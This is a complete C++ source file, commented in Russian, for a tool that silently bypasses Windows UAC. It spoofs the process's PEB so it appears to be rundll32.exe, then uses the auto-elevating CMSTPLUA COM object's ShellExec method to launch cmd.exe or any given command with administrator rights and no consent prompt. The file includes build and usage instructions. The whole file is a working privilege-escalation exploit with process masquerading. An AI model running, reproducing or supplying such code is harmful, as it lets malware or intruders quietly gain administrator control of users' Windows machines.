// uac_simple.cpp - простой обход UAC через ICMLuaUtil (CMSTPLUA)
// Тихое повышение для split-token администратора. Никаких окон UAC.
//
// Ground truth (Win11 22631.5909, измерено):
//   CLSID {3E5FC7F9-9A51-4367-9063-A120244FBEC7} CMSTPLUA, Elevation\Enabled=1
//   IID   {6EDD6D74-C007-4E75-B76A-E5740995E24C} ICMLuaUtil
//   ShellExec находится в 9-м слоте vtbl (слот 4 из интернета - неверен)
//   Перед активацией нужна PEB-маска (ImagePathName/CommandLine -> rundll32.exe)
//
// Использование:
//   uac_simple.exe                          -> cmd.exe от админа
//   uac_simple.exe "whoami /groups"         -> любая команда
//
// Сборка (MSVC x64):
//   cl /nologo /std:c++20 /EHsc /O2 /MT /DUNICODE /D_UNICODE uac_simple.cpp

#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <objbase.h>
#include <cstdio>
#include <string>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")

static const GUID CLSID_CMSTPLUA =
{ 0x3E5FC7F9, 0x9A51, 0x4367, { 0x90, 0x63, 0xA1, 0x20, 0x24, 0x4F, 0xBE, 0xC7 } };
static const GUID IID_ICMLuaUtil =
{ 0x6EDD6D74, 0xC007, 0x4E75, { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C } };

struct ICMLuaUtilVtbl
{
    HRESULT(STDMETHODCALLTYPE *QueryInterface)(void *, REFIID, void **);
    ULONG(STDMETHODCALLTYPE *AddRef)(void *);
    ULONG(STDMETHODCALLTYPE *Release)(void *);
    HRESULT(STDMETHODCALLTYPE *SetRasCredentials)(void *);
    HRESULT(STDMETHODCALLTYPE *SetRasEntryProperties)(void *);
    HRESULT(STDMETHODCALLTYPE *DeleteRasEntry)(void *);
    HRESULT(STDMETHODCALLTYPE *LaunchInfSection)(void *);
    HRESULT(STDMETHODCALLTYPE *LaunchInfSectionEx)(void *);
    HRESULT(STDMETHODCALLTYPE *CreateLayerDirectory)(void *);
    HRESULT(STDMETHODCALLTYPE *ShellExec)(void *, LPCWSTR, LPCWSTR, LPCWSTR, ULONG, ULONG);
    HRESULT(STDMETHODCALLTYPE *SetRegistryStringValue)(void *, HKEY, LPCWSTR, LPCWSTR, LPCWSTR);
    HRESULT(STDMETHODCALLTYPE *DeleteRegistryStringValue)(void *, HKEY, LPCWSTR, LPCWSTR);
    HRESULT(STDMETHODCALLTYPE *DeleteRegKeysWithoutSubKeys)(void *);
    HRESULT(STDMETHODCALLTYPE *DeleteRegTree)(void *);
};

struct ICMLuaUtil { const ICMLuaUtilVtbl *lpVtbl; };

typedef struct _MY_US { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } MY_US;
typedef struct _MY_PP
{
    BYTE r1[16];
    PVOID r2[10];
    MY_US ImagePathName;
    MY_US CommandLine;
} MY_PP;
typedef struct _MY_PEB
{
    BYTE r1[2];
    BYTE BeingDebugged;
    BYTE r2[1];
    PVOID r3[2];
    PVOID Ldr;
    MY_PP *ProcessParameters;
} MY_PEB;

// PEB-маска: AppInfo сверяет имя клиентского процесса перед тихим повышением.
// Без этого CoGetObject уходит в consent-пrompt или отказывает.
static void masquerade(const wchar_t *fake)
{
#ifdef _WIN64
    MY_PEB *peb = reinterpret_cast<MY_PEB *>(__readgsqword(0x60));
#else
    MY_PEB *peb = reinterpret_cast<MY_PEB *>(__readfsdword(0x30));
#endif
    if (!peb || !peb->ProcessParameters) return;
    MY_PP *pp = peb->ProcessParameters;
    size_t n = wcslen(fake);
    size_t bytes = (n + 1) * sizeof(wchar_t);
    auto set = [&](MY_US &us)
    {
        if (!us.Buffer || us.MaximumLength < bytes) return;
        wmemcpy(us.Buffer, fake, n);
        us.Buffer[n] = 0;
        us.Length = static_cast<USHORT>(n * sizeof(wchar_t));
    };
    set(pp->ImagePathName);
    set(pp->CommandLine);
}

// Авто-определение CLSID CMSTPLUA: ищем запись, в которой InProcServer32
// указывает на cmstplua.dll и Elevation\Enabled = 1.
static bool findCmstpluaClsid(GUID &out)
{
    const wchar_t *roots[] = {
        L"Software\\Classes\\CLSID",
        L"Software\\Classes\\WOW6432Node\\CLSID",
    };
    for (int ri = 0; ri < 2; ++ri)
    {
        HKEY hk = nullptr;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, roots[ri], 0, KEY_READ, &hk) != ERROR_SUCCESS)
            continue;
        DWORD idx = 0;
        wchar_t name[128];
        for (;;)
        {
            DWORD nlen = 128;
            if (RegEnumKeyExW(hk, idx++, name, &nlen, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS)
                break;
            wchar_t sub[320], ips[512];
            swprintf_s(sub, L"%s\\%s\\InProcServer32", roots[ri], name);
            HKEY hIps = nullptr;
            if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, sub, 0, KEY_READ, &hIps) != ERROR_SUCCESS)
                continue;
            DWORD sz = sizeof(ips), typ = 0;
            bool isCmstplua = RegQueryValueExW(hIps, L"", nullptr, &typ,
                                               (LPBYTE)ips, &sz) == ERROR_SUCCESS &&
                              typ == REG_EXPAND_SZ &&
                              _wcsicmp(ips, L"%SystemRoot%\\System32\\cmstplua.dll") == 0;
            bool elev = false;
            if (isCmstplua)
            {
                wchar_t ev[384];
                swprintf_s(ev, L"%s\\%s\\Elevation", roots[ri], name);
                HKEY hEv = nullptr;
                DWORD enabled = 0, esz = sizeof(enabled);
                elev = RegOpenKeyExW(HKEY_LOCAL_MACHINE, ev, 0, KEY_READ, &hEv) == ERROR_SUCCESS &&
                       RegQueryValueExW(hEv, L"Enabled", nullptr, nullptr,
                                        (LPBYTE)&enabled, &esz) == ERROR_SUCCESS &&
                       enabled == 1;
                if (hEv) RegCloseKey(hEv);
            }
            if (hIps) RegCloseKey(hIps);
            if (elev)
            {
                std::wstring g = name;
                if (g.size() >= 38 && g[0] == L'{' && g[37] == L'}')
                {
                    if (CLSIDFromString(g.c_str(), &out) == S_OK)
                    {
                        RegCloseKey(hk);
                        return true;
                    }
                }
            }
        }
        RegCloseKey(hk);
    }
    return false;
}

int wmain(int argc, wchar_t **argv)
{
    std::wstring payload;
    for (int i = 1; i < argc; ++i)
    {
        if (!payload.empty()) payload += L' ';
        payload += argv[i];
    }
    if (payload.empty())
        payload = L"C:\\Windows\\System32\\cmd.exe";

    masquerade(L"C:\\Windows\\System32\\rundll32.exe");

    HRESULT hr = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    if (FAILED(hr))
    {
        wprintf(L"[-] CoInitializeEx 0x%08lX\n", hr);
        return 1;
    }

    CLSID clsid{};
    if (!findCmstpluaClsid(clsid))
        clsid = CLSID_CMSTPLUA;

    wchar_t mon[192];
    swprintf_s(mon, L"Elevation:Administrator!new:{%08lX-%04hX-%04hX-%02X%02X-%02X%02X%02X%02X%02X%02X}",
        clsid.Data1, clsid.Data2, clsid.Data3,
        clsid.Data4[0], clsid.Data4[1], clsid.Data4[2], clsid.Data4[3],
        clsid.Data4[4], clsid.Data4[5], clsid.Data4[6], clsid.Data4[7]);

    BIND_OPTS3 bo{};
    bo.cbStruct = sizeof(bo);
    bo.dwClassContext = CLSCTX_LOCAL_SERVER;

    ICMLuaUtil *p = nullptr;
    hr = CoGetObject(mon, &bo, IID_ICMLuaUtil, reinterpret_cast<void **>(&p));
    wprintf(L"[*] CoGetObject 0x%08lX\n", hr);
    if (FAILED(hr) || !p)
    {
        CoUninitialize();
        return 1;
    }

    // ShellExec: слот 9 vtbl. file = cmd.exe, params = payload.
    hr = p->lpVtbl->ShellExec(p, L"C:\\Windows\\System32\\cmd.exe",
                              payload.c_str(),
                              L"C:\\Windows\\System32",
                              SEE_MASK_DEFAULT, SW_SHOW);
    wprintf(L"[*] ShellExec 0x%08lX\n", hr);

    p->lpVtbl->Release(p);
    CoUninitialize();
    return SUCCEEDED(hr) ? 0 : 1;
}
